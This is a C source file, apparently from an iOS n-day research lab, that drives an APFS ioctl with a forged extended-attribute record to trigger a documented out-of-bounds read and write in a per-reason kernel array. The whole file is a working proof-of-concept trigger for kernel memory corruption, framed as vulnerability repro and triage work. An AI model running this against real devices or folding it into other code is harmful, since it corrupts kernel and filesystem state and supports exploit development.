//
// apfsrep.c — drive the APFS spec_telemetry ioctl with a forged residency
// reason, for the residency-index OOB repro (see reports/24B156/
// com.apple.filesystems.apfs/TRIAGE_REPORT.md in ~/ios-nday-lab).
//
// 27.0.1 indexes a 7-slot per-reason array with a 4-bit on-disk field and no
// compare, so reason >= 7 reads and rewrites the neighbouring record. 27.2.1
// rejects it with a bounds compare + EINVAL.
//
// Kept in C because Swift cannot call the variadic ioctl(2).
//
#include "apfsrep.h"

#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/xattr.h>
#include <unistd.h>

#define APFS_IOC_SPEC_TELEMETRY 0xc0f84a7eUL
#define SPEC_TELEMETRY_XATTR "com.apple.apfs.spec_telemetry"

int apfsrep_run(const char *path, uint16_t reason, int32_t sub,
                char *out, size_t outlen)
{
    int fd = open(path, O_RDWR);
    if (fd < 0) {
        snprintf(out, outlen, "open failed errno=%d (%s)\n", errno, strerror(errno));
        return -1;
    }

    /* record: byte0 bit0 set; byte2 bit6 + reason in bits 2..5 */
    unsigned char rec[0x100];
    memset(rec, 0, sizeof(rec));
    rec[0] = 1;
    rec[2] = (unsigned char)(0x40 | ((reason & 0xf) << 2));

    int setrc = setxattr(path, SPEC_TELEMETRY_XATTR, rec, sizeof(rec), 0, 0);
    int seterr = errno;
    int written = snprintf(out, outlen,
                           "reason=%u sub=%d setxattr=%d errno=%d\n",
                           reason, sub, setrc, seterr);
    out += written;
    outlen -= (size_t)written;

    /* arg block: +0x18 holds a pointer to the selector word */
    unsigned char arg[0x40];
    memset(arg, 0, sizeof(arg));
    int32_t cmd = sub;
    memcpy(arg + 0x18, &(uintptr_t){ (uintptr_t)&cmd }, sizeof(uintptr_t));

    errno = 0;
    int rc = ioctl(fd, APFS_IOC_SPEC_TELEMETRY, arg);
    int ioerr = errno;
    written = snprintf(out, outlen, "ioctl rc=%d errno=%d (%s)\n",
                       rc, ioerr, strerror(ioerr));
    out += written;
    outlen -= (size_t)written;

    unsigned char back[0x100];
    ssize_t grc = getxattr(path, SPEC_TELEMETRY_XATTR, back, sizeof(back), 0, 0);
    written = snprintf(out, outlen, "getxattr rc=%zd", grc);
    out += written;
    outlen -= (size_t)written;
    if (grc > 0 && outlen > 40) {
        char hex[40];
        int n = 0;
        for (int i = 0; i < 8 && i < grc; i++)
            n += snprintf(hex + n, sizeof(hex) - (size_t)n, "%02x", back[i]);
        snprintf(out, outlen, " record[0..8]=%s", hex);
    }
    if (outlen > 1)
        snprintf(out + strlen(out), outlen, "\n");

    close(fd);
    return rc;
}

int spby_fcntl(int fd, int cmd, void *arg)
{
    return fcntl(fd, cmd, arg);
}
